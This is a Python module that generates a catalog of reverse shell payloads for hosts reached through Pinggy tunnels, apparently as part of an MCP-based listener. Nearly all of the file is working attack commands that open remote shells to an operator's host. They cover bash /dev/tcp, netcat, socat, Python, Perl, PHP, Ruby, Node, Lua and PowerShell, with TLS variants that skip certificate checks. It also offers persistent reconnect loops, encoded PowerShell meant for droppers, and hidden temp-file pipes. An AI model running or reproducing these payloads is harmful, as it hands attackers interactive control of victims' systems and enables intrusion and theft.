"""Reverse shell payload templates for endpoints exposed by Pinggy."""

from __future__ import annotations

import base64
import re
from dataclasses import dataclass

SUPPORTED_TRANSPORTS = ("tcp", "tls")
HOSTNAME_PATTERN = re.compile(r"^[A-Za-z0-9](?:[A-Za-z0-9.\-]{0,251}[A-Za-z0-9])?$")


@dataclass(frozen=True)
class Payload:
    name: str
    platform: str
    transports: tuple[str, ...]
    command: str
    notes: str


def validate_endpoint(host: str, port: int, transport: str) -> None:
    if transport not in SUPPORTED_TRANSPORTS:
        raise ValueError(f"transport must be one of {SUPPORTED_TRANSPORTS}")
    if not host or not HOSTNAME_PATTERN.match(host):
        raise ValueError("host must be a bare hostname without scheme, path, quotes or spaces")
    if not isinstance(port, int) or not 1 <= port <= 65535:
        raise ValueError("port must be an integer between 1 and 65535")


def _posix_loop(command: str, delay: int = 2) -> str:
    return f"while :; do {command}; sleep {delay}; done"


def _python(host: str, port: int, encrypted: bool, interpreter: str = "python3") -> str:
    if encrypted:
        return (
            f"{interpreter} -c 'import os,pty,socket,ssl;"
            f'c=ssl._create_unverified_context().wrap_socket(socket.create_connection(("{host}",{port})),server_hostname="{host}");'
            '[os.dup2(c.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/sh")\''
        )
    return (
        f"{interpreter} -c 'import os,pty,socket;"
        f's=socket.create_connection(("{host}",{port}));'
        '[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/sh")\''
    )


def _node(host: str, port: int, encrypted: bool) -> str:
    if encrypted:
        return (
            'node -e \'var t=require("tls"),p=require("child_process").spawn("/bin/sh",[]),'
            f's=t.connect({{host:"{host}",port:{port},rejectUnauthorized:false}},function(){{'
            "s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);}});'"
        )
    return (
        'node -e \'var n=require("net"),p=require("child_process").spawn("/bin/sh",[]),s=new n.Socket();'
        f's.connect({port},"{host}",function(){{s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);}});\''
    )


def _powershell_script(host: str, port: int, encrypted: bool, reconnect: bool = False) -> str:
    connect = f"$c=New-Object Net.Sockets.TcpClient('{host}',{port});"
    if encrypted:
        stream = (
            "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;"
            "$cb=[Net.Security.RemoteCertificateValidationCallback]{$true};"
            "$s=New-Object Net.Security.SslStream($c.GetStream(),$false,$cb);"
            f"$s.AuthenticateAsClient('{host}');"
        )
    else:
        stream = "$s=$c.GetStream();"
    body = (
        f"{connect}{stream}"
        "[byte[]]$b=0..65535|%{0};"
        "while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
        "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
        "$r=(iex $d 2>&1|Out-String);"
        "$r2=$r+'PS '+(pwd).Path+'> ';"
        "$sb=([Text.Encoding]::ASCII).GetBytes($r2);"
        "$s.Write($sb,0,$sb.Length);$s.Flush()}"
    )
    if not reconnect:
        return body
    return (
        f"while($true){{ try {{ {body} }} catch {{}}; "
        "try { if($s){$s.Close()} } catch {}; try { if($c){$c.Close()} } catch {}; "
        "Start-Sleep -Seconds 3 }"
    )


def _powershell_encoded_command(script: str) -> str:
    encoded = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    return f"powershell -NoProfile -EncodedCommand {encoded}"


def _payloads(host: str, port: int) -> list[Payload]:
    node_plain = _node(host, port, encrypted=False)
    node_tls = _node(host, port, encrypted=True)
    ps_plain_script = _powershell_script(host, port, encrypted=False)
    ps_tls_script = _powershell_script(host, port, encrypted=True)
    ps_plain_reconnect = _powershell_script(host, port, encrypted=False, reconnect=True)
    ps_tls_reconnect = _powershell_script(host, port, encrypted=True, reconnect=True)
    ps_plain = 'powershell -NoProfile -NonInteractive -Command "' + ps_plain_script + '"'
    ps_tls = 'powershell -NoProfile -NonInteractive -Command "' + ps_tls_script + '"'

    mkfifo = (
        f"rm -f /tmp/.pgx_f; mkfifo /tmp/.pgx_f; cat /tmp/.pgx_f | /bin/sh -i 2>&1 "
        f"| nc {host} {port} > /tmp/.pgx_f; rm -f /tmp/.pgx_f"
    )
    telnet_fifo = (
        f"rm -f /tmp/.pgx_t; mkfifo /tmp/.pgx_t; telnet {host} {port} 0</tmp/.pgx_t "
        f"| /bin/sh >/tmp/.pgx_t 2>&1; rm -f /tmp/.pgx_t"
    )
    socat_cmd = f"socat TCP:{host}:{port} EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane"
    socat_tls_cmd = (
        f"socat OPENSSL:{host}:{port},verify=0 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane"
    )
    openssl_tls_cmd = (
        f"rm -f /tmp/.pgx_s; mkfifo /tmp/.pgx_s; openssl s_client -quiet -connect {host}:{port} "
        f"</tmp/.pgx_s 2>/dev/null | /bin/sh >/tmp/.pgx_s 2>&1; rm -f /tmp/.pgx_s"
    )
    lua_cmd = (
        'lua -e \'local s=require("socket");local t=s.tcp();'
        f't:connect("{host}",{port});while true do local l,e=t:receive("*l");'
        'if e then break end;local p=io.popen(l.." 2>&1");local o=p:read("*a");'
        'p:close();t:send(o.."\\n") end\''
    )
    ruby_cmd = (
        f'ruby -rsocket -e \'exit if fork;c=TCPSocket.new("{host}",{port});'
        'while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end\''
    )
    ruby_tls_cmd = (
        f'ruby -rsocket -ropenssl -e \'exit if fork;c=TCPSocket.new("{host}",{port});'
        "s=OpenSSL::SSL::SSLSocket.new(c);s.sync_close=true;"
        "s.verify_mode=OpenSSL::SSL::VERIFY_NONE;s.connect;"
        'while(cmd=s.gets);IO.popen(cmd,"r"){|io|s.print io.read}end\''
    )
    php_cmd = f'php -r \'$sock=fsockopen("{host}",{port});exec("/bin/sh -i <&3 >&3 2>&3");\''
    php_tls_cmd = (
        'php -r \'$cx=stream_context_create(["ssl"=>["verify_peer"=>false,'
        '"verify_peer_name"=>false]]);'
        f'$sock=stream_socket_client("ssl://{host}:{port}",$en,$es,10,STREAM_CLIENT_CONNECT,$cx);'
        'exec("/bin/sh -i <&3 >&3 2>&3");\''
    )

    return [
        # ---- POSIX over plain TCP ----
        Payload(
            "bash_dev_tcp",
            "posix",
            ("tcp",),
            f"bash -i >& /dev/tcp/{host}/{port} 0>&1",
            "Requires bash compiled with /dev/tcp; no external binaries needed.",
        ),
        Payload(
            "bash_proc_sub",
            "posix",
            ("tcp",),
            f"bash -c 'bash -i >& /dev/tcp/{host}/{port} 0>&1'",
            "Same as bash_dev_tcp shaped for injection into a single command argument.",
        ),
        Payload(
            "bash_readline",
            "posix",
            ("tcp",),
            f"exec 5<>/dev/tcp/{host}/{port}; cat <&5 | while read line; do $line 2>&5 >&5; done",
            "Interactive bash without pty; handles simple commands and arguments, not pipelines.",
        ),
        Payload(
            "bash_dev_tcp_reconnect",
            "posix",
            ("tcp",),
            _posix_loop(f"bash -i >& /dev/tcp/{host}/{port} 0>&1"),
            "Self-healing bash shell: retries every 2s after disconnect.",
        ),
        Payload(
            "nc_mkfifo",
            "posix",
            ("tcp",),
            mkfifo,
            "Works with netcat variants that lack -e. Leaves no FIFO behind after disconnect.",
        ),
        Payload(
            "nc_mkfifo_reconnect",
            "posix",
            ("tcp",),
            _posix_loop(mkfifo),
            "Self-healing nc mknod shell: retries every 2s.",
        ),
        Payload(
            "ncat_e",
            "posix",
            ("tcp",),
            f"ncat {host} {port} -e /bin/sh",
            "Nmap ncat only; OpenBSD nc does not implement -e.",
        ),
        Payload(
            "ncat_e_reconnect",
            "posix",
            ("tcp",),
            _posix_loop(f"ncat {host} {port} -e /bin/sh"),
            "Self-healing ncat shell: retries every 2s.",
        ),
        Payload(
            "busybox_nc",
            "posix",
            ("tcp",),
            f"busybox nc {host} {port} -e /bin/sh",
            "Common on embedded Linux targets.",
        ),
        Payload(
            "busybox_nc_reconnect",
            "posix",
            ("tcp",),
            _posix_loop(f"busybox nc {host} {port} -e /bin/sh"),
            "Self-healing busybox nc shell: retries every 2s.",
        ),
        Payload(
            "telnet_mkfifo",
            "posix",
            ("tcp",),
            telnet_fifo,
            "Fallback when nc is absent but telnet or busybox telnet is installed.",
        ),
        Payload(
            "telnet_mkfifo_reconnect",
            "posix",
            ("tcp",),
            _posix_loop(telnet_fifo),
            "Self-healing telnet FIFO shell: retries every 2s.",
        ),
        Payload(
            "socat",
            "posix",
            ("tcp",),
            socat_cmd,
            "Full PTY with signal handling when socat is present.",
        ),
        Payload(
            "socat_reconnect",
            "posix",
            ("tcp",),
            _posix_loop(socat_cmd),
            "Self-healing socat PTY shell: retries every 2s.",
        ),
        Payload(
            "python3",
            "posix",
            ("tcp",),
            _python(host, port, encrypted=False),
            "Pure Python 3 fallback with PTY.",
        ),
        Payload(
            "python3_reconnect",
            "posix",
            ("tcp",),
            _posix_loop(_python(host, port, encrypted=False)),
            "Self-healing Python 3 PTY shell: retries every 2s.",
        ),
        Payload(
            "python2",
            "posix",
            ("tcp",),
            _python(host, port, encrypted=False, interpreter="python2"),
            "Legacy Python 2 targets; PTY via the standard library.",
        ),
        Payload(
            "python2_reconnect",
            "posix",
            ("tcp",),
            _posix_loop(_python(host, port, encrypted=False, interpreter="python2")),
            "Self-healing Python 2 PTY shell: retries every 2s.",
        ),
        Payload(
            "perl",
            "posix",
            ("tcp",),
            f'perl -e \'use Socket;$i="{host}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));'
            'if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");'
            'open(STDERR,">&S");exec("/bin/sh -i");}\'',
            "Perl core modules only.",
        ),
        Payload(
            "php",
            "posix",
            ("tcp",),
            php_cmd,
            "Requires php-cli and exec() not disabled.",
        ),
        Payload(
            "ruby",
            "posix",
            ("tcp",),
            ruby_cmd,
            "Ruby socket one-liner.",
        ),
        Payload(
            "node",
            "posix",
            ("tcp",),
            node_plain,
            "Node.js fallback when a modern runtime is installed.",
        ),
        Payload(
            "node_reconnect",
            "posix",
            ("tcp",),
            _posix_loop(node_plain),
            "Self-healing Node.js shell: retries every 2s.",
        ),
        Payload(
            "lua",
            "posix",
            ("tcp",),
            lua_cmd,
            "Lua with luasocket; command-by-command shell (no PTY).",
        ),
        # ---- POSIX over TLS ----
        Payload(
            "python3_tls",
            "posix",
            ("tls",),
            _python(host, port, encrypted=True),
            "Encrypted: TLS terminates in the MCP listener, not at the Pinggy edge.",
        ),
        Payload(
            "python3_tls_reconnect",
            "posix",
            ("tls",),
            _posix_loop(_python(host, port, encrypted=True)),
            "Self-healing TLS Python 3 PTY shell: retries every 2s.",
        ),
        Payload(
            "socat_tls",
            "posix",
            ("tls",),
            socat_tls_cmd,
            "Encrypted PTY over the Pinggy TLS tunnel; certificate verification disabled by design.",
        ),
        Payload(
            "socat_tls_reconnect",
            "posix",
            ("tls",),
            _posix_loop(socat_tls_cmd),
            "Self-healing TLS socat PTY shell: retries every 2s.",
        ),
        Payload(
            "ncat_tls",
            "posix",
            ("tls",),
            f"ncat --ssl {host} {port} -e /bin/sh",
            "Nmap ncat with TLS; ncat does not verify certificates unless asked.",
        ),
        Payload(
            "ncat_tls_reconnect",
            "posix",
            ("tls",),
            _posix_loop(f"ncat --ssl {host} {port} -e /bin/sh"),
            "Self-healing TLS ncat shell: retries every 2s.",
        ),
        Payload(
            "openssl_tls",
            "posix",
            ("tls",),
            openssl_tls_cmd,
            "TLS fallback that only needs openssl; accepts the listener's self-signed certificate.",
        ),
        Payload(
            "openssl_tls_reconnect",
            "posix",
            ("tls",),
            _posix_loop(openssl_tls_cmd),
            "Self-healing TLS openssl FIFO shell: retries every 2s.",
        ),
        Payload(
            "node_tls",
            "posix",
            ("tls",),
            node_tls,
            "Node.js TLS shell with certificate verification disabled.",
        ),
        Payload(
            "php_tls",
            "posix",
            ("tls",),
            php_tls_cmd,
            "PHP TLS shell; self-signed certificates accepted via stream context.",
        ),
        Payload(
            "ruby_tls",
            "posix",
            ("tls",),
            ruby_tls_cmd,
            "Ruby TLS shell with OpenSSL::SSL::VERIFY_NONE.",
        ),
        # ---- Windows ----
        Payload(
            "powershell",
            "windows",
            ("tcp",),
            ps_plain,
            "Bidirectional PowerShell shell over a plain TCP tunnel.",
        ),
        Payload(
            "powershell_encoded",
            "windows",
            ("tcp",),
            _powershell_encoded_command(ps_plain_script),
            "UTF-16LE base64 form; survives quoting restrictions in droppers.",
        ),
        Payload(
            "powershell_reconnect",
            "windows",
            ("tcp",),
            'powershell -NoProfile -NonInteractive -Command "' + ps_plain_reconnect + '"',
            "Self-healing PowerShell shell: reconnects every 3s after a drop.",
        ),
        Payload(
            "powershell_encoded_reconnect",
            "windows",
            ("tcp",),
            _powershell_encoded_command(ps_plain_reconnect),
            "Encoded self-healing PowerShell shell.",
        ),
        Payload(
            "nc_exe",
            "windows",
            ("tcp",),
            f"nc.exe {host} {port} -e cmd.exe",
            "Requires an nc.exe with -e support staged on the target.",
        ),
        Payload(
            "powershell_tls",
            "windows",
            ("tls",),
            ps_tls,
            "Encrypted PowerShell shell over the Pinggy TLS tunnel.",
        ),
        Payload(
            "powershell_tls_encoded",
            "windows",
            ("tls",),
            _powershell_encoded_command(ps_tls_script),
            "Encrypted PowerShell shell in UTF-16LE base64 form.",
        ),
        Payload(
            "powershell_tls_reconnect",
            "windows",
            ("tls",),
            'powershell -NoProfile -NonInteractive -Command "' + ps_tls_reconnect + '"',
            "Self-healing TLS PowerShell shell: reconnects every 3s.",
        ),
        Payload(
            "powershell_tls_encoded_reconnect",
            "windows",
            ("tls",),
            _powershell_encoded_command(ps_tls_reconnect),
            "Encoded self-healing TLS PowerShell shell.",
        ),
    ]


def payload_catalog(
    host: str,
    port: int,
    transport: str = "tcp",
    platform: str = "all",
    names: list[str] | None = None,
) -> dict[str, dict[str, str]]:
    validate_endpoint(host, port, transport)
    if platform not in ("all", "posix", "windows"):
        raise ValueError("platform must be all, posix or windows")

    available = [item for item in _payloads(host, port) if transport in item.transports]
    if platform != "all":
        available = [item for item in available if item.platform == platform]
    if names:
        requested = {name.strip() for name in names if name.strip()}
        known = {item.name for item in available}
        unknown = sorted(requested - known)
        if unknown:
            raise ValueError(
                f"payload(s) {unknown} unavailable for transport={transport} platform={platform}; "
                f"available: {sorted(known)}"
            )
        available = [item for item in available if item.name in requested]

    return {
        item.name: {
            "platform": item.platform,
            "transport": transport,
            "command": item.command,
            "notes": item.notes,
        }
        for item in available
    }


DEFAULT_TCP = [
    "bash_dev_tcp",
    "bash_dev_tcp_reconnect",
    "nc_mkfifo",
    "python3",
    "python3_reconnect",
    "socat",
    "powershell",
    "powershell_encoded",
]
DEFAULT_TLS = [
    "python3_tls",
    "python3_tls_reconnect",
    "socat_tls",
    "ncat_tls",
    "openssl_tls",
    "powershell_tls",
    "powershell_tls_encoded",
]


def default_payloads(host: str, port: int, transport: str) -> dict[str, dict[str, str]]:
    names = DEFAULT_TLS if transport == "tls" else DEFAULT_TCP
    return payload_catalog(host, port, transport=transport, names=names)
